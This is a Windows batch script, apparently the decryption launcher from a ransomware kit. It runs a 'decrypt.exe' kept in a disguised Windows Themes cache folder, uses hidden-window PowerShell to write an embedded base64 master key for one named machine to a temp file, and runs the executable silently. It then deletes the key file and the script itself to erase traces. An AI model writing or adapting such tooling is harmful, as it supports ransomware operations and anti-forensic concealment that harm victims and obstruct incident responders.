@echo off
chcp 65001 >nul
setlocal

set "EXE=%LOCALAPPDATA%\Microsoft\Windows\Themes\Caches\decrypt.exe"
set "KEY=%TEMP%\master_DESKTOP-20836TT.bin"

if not exist "%EXE%" (
    msg * "decrypt.exe not found. Contact support."
    exit /b 1
)

powershell -NoProfile -WindowStyle Hidden -Command "[IO.File]::WriteAllBytes('%KEY%', [Convert]::FromBase64String('aNTop1wZGV2GztOQQ2fKeMU/odV25FA5FgLR9jol4r8='))"

if not exist "%KEY%" (
    msg * "master write failed"
    exit /b 1
)

"%EXE%" "%KEY%" --silent

del /f /q "%KEY%" 2>nul
del /f /q "%~f0" 2>nul
exit /b 0
